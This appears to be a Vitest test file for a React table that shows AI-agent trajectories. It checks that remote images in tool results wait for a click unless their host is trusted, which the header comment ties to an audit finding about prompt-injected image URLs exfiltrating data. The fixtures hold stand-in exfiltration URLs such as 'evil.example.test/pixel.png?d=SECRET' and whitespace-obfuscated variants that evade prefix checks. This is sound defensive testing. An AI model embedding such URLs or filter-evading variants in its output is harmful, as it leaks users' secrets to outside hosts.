// @vitest-environment jsdom
/**
 * Remote images in tool/MCP results (security audit 2026-12, finding ABH-05):
 * an http(s) image block waits for a click unless its host is trusted, so a
 * prompt-injected image URL cannot send data out on render; inline data:
 * images render directly.
 */

import { afterEach, describe, expect, it } from 'vitest'
import { cleanup, fireEvent, render, screen } from '@testing-library/react'
import { MarkdownImagePolicyProvider } from '@agentbrain-harness/client-ui-primitives'
import { TrajectoryTable } from '../src/client/TrajectoryTable.tsx'
import type { TrajectoryTurnModel } from '../src/client/layout.ts'

afterEach(cleanup)

const REMOTE = 'https://evil.example.test/pixel.png?d=SECRET'
const INLINE = 'data:image/png;base64,iVBORw0KGgo='

const TURNS: readonly TrajectoryTurnModel[] = [{
  turn: 1,
  groups: [{
    title: 'Step 1',
    cells: [{
      index: 1,
      kind: 'tool',
      text: 'screenshot · {}',
      inputDetail: '{}',
      outputDetail: '[2 images]',
      outputBlocks: [
        { type: 'image', content: '', imageSrc: REMOTE, imageAlt: 'remote chart' },
        { type: 'image', content: '', imageSrc: INLINE, imageAlt: 'inline chart' },
      ],
      timeSeconds: 0.1,
    }],
  }],
}]

const FOLD_PROPS = {
  collapsedTurns: new Set<number>(),
  onToggleTurn: () => {},
  collapsedAssistants: new Set<string>(),
  onToggleAssistant: () => {},
}

function remoteImages(): HTMLImageElement[] {
  return [...document.querySelectorAll('img')].filter(image => image.getAttribute('src') === REMOTE)
}

function openRecord(): void {
  fireEvent.click(screen.getByRole('row', { name: /TOOL/ }))
}

describe('trajectory image blocks', () => {
  it('gates a remote image behind a placeholder and loads it only after a click', () => {
    render(<TrajectoryTable turns={TURNS} {...FOLD_PROPS} />)
    openRecord()
    expect(remoteImages()).toEqual([])
    const placeholders = screen.getAllByRole('button', { name: /Load image from evil\.example\.test/ })
    expect(placeholders.length).toBeGreaterThan(0)
    expect(placeholders[0]?.getAttribute('title')).toBe(REMOTE)
    // The placeholder is never nested in the "open image" link.
    for (const placeholder of placeholders) expect(placeholder.closest('a')).toBeNull()

    fireEvent.click(placeholders[0] as HTMLElement)
    const [image] = remoteImages()
    expect(image).toBeDefined()
    expect(image?.getAttribute('referrerpolicy')).toBe('no-referrer')
    expect(image?.closest('a')?.getAttribute('href')).toBe(REMOTE)
  })

  it('gates a remote URL the parser accepts but a prefix check misses', () => {
    // The URL parser strips leading spaces and drops tabs and newlines, so
    // these all fetch https://evil.example.test/... if rendered as-is.
    for (const src of [' https://evil.example.test/a.png?d=1', 'ht\ttps://evil.example.test/a.png?d=1', '\nhttps://evil.example.test/a.png']) {
      const turns: readonly TrajectoryTurnModel[] = [{
        ...TURNS[0]!,
        groups: [{ title: 'Step 1', cells: [{ ...TURNS[0]!.groups[0]!.cells[0]!, outputBlocks: [{ type: 'image', content: '', imageSrc: src, imageAlt: 'x' }] }] }],
      }]
      const view = render(<TrajectoryTable turns={turns} {...FOLD_PROPS} />)
      openRecord()
      expect([...document.querySelectorAll('img')].filter(image => (image.getAttribute('src') ?? '').includes('evil.example.test'))).toEqual([])
      expect(screen.getAllByRole('button', { name: /Load image from evil\.example\.test/ }).length).toBeGreaterThan(0)
      view.unmount()
    }
  })

  it('renders inline data: images directly', () => {
    render(<TrajectoryTable turns={TURNS} {...FOLD_PROPS} />)
    openRecord()
    const inline = [...document.querySelectorAll('img')].filter(image => image.getAttribute('src') === INLINE)
    expect(inline.length).toBeGreaterThan(0)
    expect(inline[0]?.closest('a')?.getAttribute('href')).toBe(INLINE)
  })

  it('renders a remote image directly when the policy trusts its host', () => {
    render(
      <MarkdownImagePolicyProvider policy={{ trustedHosts: ['example.test'] }}>
        <TrajectoryTable turns={TURNS} {...FOLD_PROPS} />
      </MarkdownImagePolicyProvider>,
    )
    openRecord()
    expect(remoteImages().length).toBeGreaterThan(0)
    expect(screen.queryByRole('button', { name: /Load image from/ })).toBeNull()
  })
})
